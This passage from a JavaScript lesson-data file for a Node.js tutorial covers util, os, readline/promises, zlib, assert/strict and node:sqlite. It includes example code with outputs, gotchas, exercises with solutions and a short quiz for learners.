          p: '<p><code>util.promisify(fn)</code> wraps a function that takes an <b>error-first callback as its last argument</b> and returns a version that returns a promise. Most of Node core already has promise APIs (<code>fs/promises</code>, <code>timers/promises</code>, <code>dns/promises</code>), so you mainly need this for older libraries and a few core functions like <code>crypto.scrypt</code> and <code>child_process.execFile</code>. <code>util.callbackify</code> goes the other way.</p>',
          code: `const util = require('node:util');

// an old-style library function: callback last, error first
function legacyLookup(id, cb) {
  setTimeout(() => (id > 0 ? cb(null, { id, name: 'Ana' }) : cb(new Error('bad id'))), 5);
}

const lookup = util.promisify(legacyLookup);

(async () => {
  console.log(await lookup(7));
  try {
    await lookup(-1);
  } catch (err) {
    console.log('rejected:', err.message);
  }
})();`,
          out: `{ id: 7, name: 'Ana' }
rejected: bad id`,
          tip: 'If a method uses <code>this</code>, bind it first: <code>util.promisify(client.get.bind(client))</code>. Otherwise it loses its object and fails strangely.',
        },
        {
          h: 'util.inspect and util.format: seeing your data',
          p: '<p><code>console.log</code> uses <code>util.inspect</code> under the hood. By default it only shows <b>2 levels</b> of nesting — deeper objects become <code>[Object]</code>. Call <code>util.inspect(obj, { depth: null })</code> to see everything. <code>util.format</code> is the printf-style formatter behind <code>console.log(\'%s\', x)</code>: <code>%s</code> string, <code>%d</code> number, <code>%i</code> integer, <code>%j</code> JSON, <code>%o</code> object.</p>',
          code: `const util = require('node:util');
const order = { id: 'o_1', customer: { name: 'Ana', address: { city: 'Lisbon', geo: { lat: 38.7, lng: -9.1 } } } };

console.log(order);                                              // depth 2 by default
console.log(util.inspect(order, { depth: null }));               // everything
console.log(util.format('%s placed %d orders (%o)', 'Ana', 3, { vip: true }));
console.log(util.format('%j | %i', { a: 1 }, 42.9));`,
          out: `{
  id: 'o_1',
  customer: { name: 'Ana', address: { city: 'Lisbon', geo: [Object] } }
}
{
  id: 'o_1',
  customer: {
    name: 'Ana',
    address: { city: 'Lisbon', geo: { lat: 38.7, lng: -9.1 } }
  }
}
Ana placed 3 orders ({ vip: true })
{"a":1} | 42`,
          tip: 'Customise how your class prints by defining <code>[util.inspect.custom]()</code> — handy to hide secrets (<code>password: \'***\'</code>) in logs.',
        },
        {
          h: 'util.types and util.isDeepStrictEqual',
          p: '<p><code>util.types</code> has reliable type checks that work across realms (e.g. objects from <code>vm</code> or worker threads) where <code>instanceof</code> fails: <code>isPromise</code>, <code>isDate</code>, <code>isRegExp</code>, <code>isAsyncFunction</code>, <code>isNativeError</code>, typed array checks and more. <code>util.isDeepStrictEqual(a, b)</code> compares structures deeply — no lodash needed.</p>',
          code: `const { types, isDeepStrictEqual } = require('node:util');

console.log(types.isPromise(Promise.resolve()), types.isPromise({ then() {} }));
console.log(types.isDate(new Date()), types.isRegExp(/x/), types.isAsyncFunction(async () => {}));
console.log(types.isNativeError(new TypeError('x')));
console.log(isDeepStrictEqual({ a: [1, 2] }, { a: [1, 2] }), isDeepStrictEqual({ a: 1 }, { a: '1' }));`,
          out: `true false
true true true
true
true false`,
        },
        {
          h: 'parseArgs, styleText and deprecate: CLI helpers',
          p: '<ul><li><code>util.parseArgs</code> — built-in argument parser (see the process lesson).</li><li><code>util.styleText(format, text)</code> — ANSI colours and styles (<code>\'red\'</code>, <code>\'bold\'</code>, <code>[\'bold\', \'green\']</code>…) without chalk. Added in Node 20.12/21.7 and stable in recent 22.x and 24; newer versions also skip the escape codes automatically when output isn’t a terminal or <code>NO_COLOR</code> is set.</li><li><code>util.deprecate(fn, message, code)</code> — wraps a function so it prints a <code>DeprecationWarning</code> the first time it’s called. Use it in your own libraries when retiring an API.</li></ul>',
          code: `const { styleText, deprecate } = require('node:util');

console.log(styleText('green', '✔ 42 tests passed'));
console.log(styleText(['bold', 'red'], '✖ 1 failed'));

const oldConnect = deprecate(
  (url) => \`connected to \${url}\`,
  'oldConnect() is deprecated. Use connect() instead.',
  'DEP_MYLIB_001',
);
oldConnect('db://a');   // stderr: (node:1234) [DEP_MYLIB_001] DeprecationWarning: oldConnect() is deprecated...
oldConnect('db://b');   // warns only once`,
        },
        {
          h: 'os: CPUs, memory and platform details',
          p: '<p>The <code>os</code> module describes the machine. The ones you’ll actually use:</p><ul><li><code>os.availableParallelism()</code> — how many threads of work make sense (Node 18.14+/19.4+). Prefer it over <code>os.cpus().length</code> when sizing worker pools or cluster forks.</li><li><code>os.totalmem()</code> / <code>os.freemem()</code> — bytes. Note: in containers these show the <b>host</b>, not your cgroup limit (see <code>process.constrainedMemory()</code>).</li><li><code>os.EOL</code> — <code>\'\\n\'</code> on POSIX, <code>\'\\r\\n\'</code> on Windows.</li><li><code>os.tmpdir()</code>, <code>os.homedir()</code>, <code>os.hostname()</code>, <code>os.platform()</code>, <code>os.arch()</code>, <code>os.loadavg()</code>.</li></ul>',
          code: `const os = require('node:os');

const workers = Math.max(1, os.availableParallelism() - 1);   // leave one core for the main thread
console.log(\`starting \${workers} workers on \${os.platform()}/\${os.arch()}\`);
console.log(\`memory: \${(os.freemem() / 1e9).toFixed(1)} GB free of \${(os.totalmem() / 1e9).toFixed(1)} GB\`);
console.log('temp files go in', os.tmpdir());

const csv = ['id,name', '1,Ana'].join(os.EOL);   // native line endings for files users open`,
        },
        {
          h: 'readline/promises: interactive CLIs and line-by-line reading',
          p: '<p><code>node:readline/promises</code> gives you <code>rl.question()</code> that returns a promise — perfect for setup wizards and confirmations. The same module reads any stream <b>line by line</b> with <code>for await</code>, which is the standard way to process big log or CSV files.</p>',
          code: `import * as readline from 'node:readline/promises';
import { stdin as input, stdout as output } from 'node:process';

const rl = readline.createInterface({ input, output });
const name = await rl.question('Project name? ');
const ts = await rl.question('Use TypeScript? (y/n) ');
rl.close();

console.log(\`Creating \${name} with \${ts.trim().toLowerCase() === 'y' ? 'TypeScript' : 'JavaScript'}\`);`,
          lang: 'mjs',
          tip: 'Reading lines from a file: <code>for await (const line of readline.createInterface({ input: createReadStream(\'app.log\'), crlfDelay: Infinity })) { … }</code>. <code>crlfDelay: Infinity</code> treats <code>\\r\\n</code> as one line break.',
        },
        {
          h: 'zlib: gzip and brotli',
          p: '<p><code>node:zlib</code> compresses and decompresses with gzip/deflate and Brotli (and, in recent versions, an experimental Zstandard). Use the <b>stream</b> versions (<code>createGzip</code>, <code>createBrotliCompress</code>) for files and HTTP bodies, and the promise/sync helpers for small payloads like cache entries. Brotli usually compresses text better; gzip is faster and universal.</p>',
          code: `const zlib = require('node:zlib');
const { promisify } = require('node:util');
const gzip = promisify(zlib.gzip);

const json = JSON.stringify(Array.from({ length: 200 }, (_, i) => ({ id: i, status: 'active' })));

(async () => {
  const gz = await gzip(json);
  const br = zlib.brotliCompressSync(json);
  console.log('raw', json.length, '| gzip smaller than 1/5:', gz.length < json.length / 5, '| brotli < gzip:', br.length < gz.length);
  console.log(zlib.gunzipSync(gz).toString() === json);
})();`,
          out: `raw 5691 | gzip smaller than 1/5: true | brotli < gzip: true
true`,
          tip: 'Decompressing untrusted input? Set <code>maxOutputLength</code> to protect against “zip bombs” — a tiny payload that expands to gigabytes.',
        },
        {
          h: 'node:assert and node:sqlite',
          p: '<p><b><code>node:assert/strict</code></b> throws an <code>AssertionError</code> when a condition fails — use it in tests (with <code>node:test</code>) and to guard invariants in scripts. Always use the <b>strict</b> variant: the legacy <code>assert.equal</code> uses <code>==</code>.</p><p><b><code>node:sqlite</code></b> is an embedded SQLite database built into Node: no native npm module to compile. It arrived in Node 22.5 behind a flag and no longer needs the flag in current 22.x and 24, but it is still not marked fully stable — check the stability index in the docs for your version. Great for CLIs, local caches, tests and small apps.</p>',
          code: `import assert from 'node:assert/strict';
import { DatabaseSync } from 'node:sqlite';

assert.equal(1 + 1, 2);
assert.deepEqual({ a: [1, 2] }, { a: [1, 2] });
assert.throws(() => JSON.parse('{bad'), SyntaxError);
try {
  assert.equal('1', 1);             // strict: '1' !== 1
} catch (err) {
  console.log(err.name, err.code);
}

const db = new DatabaseSync(':memory:');         // or a file path like 'app.db'
db.exec('CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT UNIQUE)');
const insert = db.prepare('INSERT INTO users (email) VALUES (?)');   // parameters, not string concat
insert.run('ana@example.com');
insert.run('bo@example.com');
console.log(db.prepare('SELECT id, email FROM users WHERE id > ?').all(0));
db.close();`,
          lang: 'mjs',
          out: `AssertionError ERR_ASSERTION
[
  [Object: null prototype] { id: 1, email: 'ana@example.com' },
  [Object: null prototype] { id: 2, email: 'bo@example.com' }
]`,
        },
        {
          h: 'A map of the rest of the standard library',
          p: '<table class="cmp-table"><tr><th>Module</th><th>What it’s for</th></tr><tr><td><code>node:http</code>, <code>https</code>, <code>http2</code></td><td>HTTP servers and clients (most apps use a framework on top)</td></tr><tr><td><code>node:net</code>, <code>dgram</code>, <code>tls</code></td><td>Raw TCP, UDP and TLS sockets</td></tr><tr><td><code>node:dns</code></td><td>Name lookups (<code>dns/promises</code>)</td></tr><tr><td><code>node:timers/promises</code></td><td><code>await setTimeout(ms)</code>, <code>setInterval</code> as async iterator</td></tr><tr><td><code>node:worker_threads</code></td><td>Run CPU-heavy JS on other threads</td></tr><tr><td><code>node:cluster</code></td><td>Fork one server process per CPU sharing a port</td></tr><tr><td><code>node:test</code></td><td>Built-in test runner with mocks and coverage</td></tr><tr><td><code>node:perf_hooks</code></td><td>Performance timing, event-loop delay histograms</td></tr><tr><td><code>node:async_hooks</code></td><td><code>AsyncLocalStorage</code> for request-scoped context (request IDs in logs)</td></tr><tr><td><code>node:diagnostics_channel</code></td><td>Publish/subscribe hooks used by APM and tracing tools</td></tr><tr><td><code>node:v8</code>, <code>node:inspector</code></td><td>Heap snapshots, heap stats, programmatic debugger/profiler</td></tr><tr><td><code>node:vm</code></td><td>Run code in a separate context (<b>not</b> a security sandbox)</td></tr><tr><td><code>node:stream/consumers</code></td><td><code>await text(stream)</code>, <code>json(stream)</code>, <code>buffer(stream)</code></td></tr><tr><td><code>node:string_decoder</code></td><td>Decode multi-byte text split across chunks</td></tr><tr><td><code>node:querystring</code>, <code>punycode</code>, <code>domain</code></td><td>Legacy — prefer <code>URLSearchParams</code>, <code>URL</code>, proper error handling</td></tr></table><p>Run <code>node -p "require(\'node:module\').builtinModules"</code> to list every built-in in your version.</p>',
        },
      ],
      gotchas: [
        '<code>util.promisify</code> only works with error-first callbacks passed as the <b>last</b> argument; methods that use <code>this</code> must be bound first.',
        '<code>console.log</code> hides objects nested deeper than 2 levels as <code>[Object]</code> — use <code>util.inspect(x, { depth: null })</code> or <code>console.dir(x, { depth: null })</code>.',
        'Legacy <code>assert.equal</code> uses loose <code>==</code> (so <code>\'1\' == 1</code> passes). Import <code>node:assert/strict</code>.',
        '<code>os.cpus().length</code> and <code>os.totalmem()</code> report the host machine, not your container’s limits. Prefer <code>os.availableParallelism()</code> (respects CPU affinity) and check <code>process.constrainedMemory()</code> for the cgroup memory limit.',
        '<code>node:vm</code> is not a sandbox — untrusted code can escape it. Use separate processes/containers for untrusted code.',
        'Decompressing user uploads without <code>maxOutputLength</code> allows zip bombs to exhaust memory.',
        '<code>node:sqlite</code> is newer and still evolving; check its stability level and API in the docs for your Node version before relying on it in production.',
      ],
      tryit: [
        { task: 'Promisify <code>dns.lookup</code> yourself with <code>util.promisify</code> and look up <code>localhost</code>. Then do the same with <code>node:dns/promises</code>.', sol: `import dns from 'node:dns';
import { promisify } from 'node:util';
import { lookup } from 'node:dns/promises';

const lookupP = promisify(dns.lookup);
console.log(await lookupP('localhost'));   // { address: '127.0.0.1' or '::1', family: 4 or 6 }
console.log(await lookup('localhost'));`, lang: 'mjs' },
        { task: 'Write a <code>confirm(question)</code> helper with <code>readline/promises</code> that resolves <code>true</code> for “y”/“yes”, and use it before deleting a folder.', sol: `import * as readline from 'node:readline/promises';
import { stdin, stdout } from 'node:process';

async function confirm(question) {
  const rl = readline.createInterface({ input: stdin, output: stdout });
  try {
    const answer = (await rl.question(question + ' (y/N) ')).trim().toLowerCase();
    return answer === 'y' || answer === 'yes';
  } finally {
    rl.close();
  }
}
if (await confirm('Delete ./dist?')) console.log('deleting...');
else console.log('aborted');`, lang: 'mjs' },
        { task: 'Give a <code>User</code> class a custom inspect output that hides the <code>passwordHash</code> field when logged.', sol: `const util = require('node:util');

class User {
  constructor(email, passwordHash) { this.email = email; this.passwordHash = passwordHash; }
  [util.inspect.custom]() {
    return \`User<\${this.email}, passwordHash: ***>\`;
  }
}
console.log(new User('ana@example.com', 'scrypt$abc$def'));   // User<ana@example.com, passwordHash: ***>` },
        { task: 'Make a tiny persistent visit counter with <code>node:sqlite</code>: a table <code>visits(path TEXT PRIMARY KEY, n INTEGER)</code>, an upsert for <code>/home</code>, and print the count.', sol: `import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync('visits.db');
db.exec('CREATE TABLE IF NOT EXISTS visits (path TEXT PRIMARY KEY, n INTEGER NOT NULL)');
db.prepare('INSERT INTO visits (path, n) VALUES (?, 1) ON CONFLICT(path) DO UPDATE SET n = n + 1').run('/home');
console.log(db.prepare('SELECT n FROM visits WHERE path = ?').get('/home'));
db.close();`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'Which function can <code>util.promisify</code> wrap directly?', opts: ['A function returning a promise', 'fn(cb, arg) with the callback first', 'fn(arg, (err, value) =&gt; …) with an error-first callback last', 'An EventEmitter'], a: 2, why: 'promisify expects Node’s convention: the last argument is a callback called as (err, value).' },
        { q: '<code>console.log(obj)</code> shows <code>geo: [Object]</code>. Why?', opts: ['geo is a circular reference', 'util.inspect stops at depth 2 by default', 'geo is a class instance', 'geo is undefined'], a: 1, why: 'console.log formats with util.inspect, whose default depth is 2. Use { depth: null } to print everything.' },
        { q: 'Which import gives assertions that use strict equality?', opts: ['node:assert (legacy assert.equal)', 'node:assert/strict', 'node:util/types', 'node:test'], a: 1, why: 'node:assert/strict maps equal/deepEqual to their strict versions. The legacy assert.equal uses ==.' },
        { q: 'You size a worker pool inside a container pinned to 2 CPUs (<code>--cpuset-cpus=0,1</code>) on a 64-core host. Which is best?', opts: ['os.cpus().length', 'os.availableParallelism()', 'os.loadavg()', 'Always 4'], a: 1, why: 'availableParallelism() reflects the parallelism actually available to the process (it respects CPU affinity), whereas cpus().length lists every CPU on the host.' },
        { q: 'What is <code>util.styleText</code> for?', opts: ['Formatting dates', 'Adding ANSI colours/styles to terminal text without a dependency', 'Escaping HTML', 'Pretty-printing JSON'], a: 1, why: 'styleText wraps text in ANSI escape codes like red, bold or green, replacing small libraries such as chalk for simple cases.' },
        { q: 'Which statement about <code>node:vm</code> is true?', opts: ['It safely sandboxes untrusted code', 'It runs code in a separate V8 context but is not a security boundary', 'It starts a new OS process', 'It is the same as worker_threads'], a: 1, why: 'The docs warn that vm is not a security mechanism; untrusted code can escape it.' },
      ],
      keywords: ['util.promisify', 'util.inspect', 'util.format', 'util.types', 'isDeepStrictEqual', 'util.styleText', 'util.deprecate', 'os.availableParallelism', 'readline/promises', 'zlib', 'node:assert/strict', 'node:sqlite'],
      docs: [
        ['Util — Node.js docs', 'https://nodejs.org/api/util.html'],
        ['OS — Node.js docs', 'https://nodejs.org/api/os.html'],
        ['Readline — Node.js docs', 'https://nodejs.org/api/readline.html'],
        ['Zlib — Node.js docs', 'https://nodejs.org/api/zlib.html'],
        ['Assert — Node.js docs', 'https://nodejs.org/api/assert.html'],
        ['SQLite — Node.js docs', 'https://nodejs.org/api/sqlite.html'],
      ],
      related: ['process-env', 'testing', 'streams', 'callbacks', 'worker-threads'],
    },

  ]);
})(window.SD);
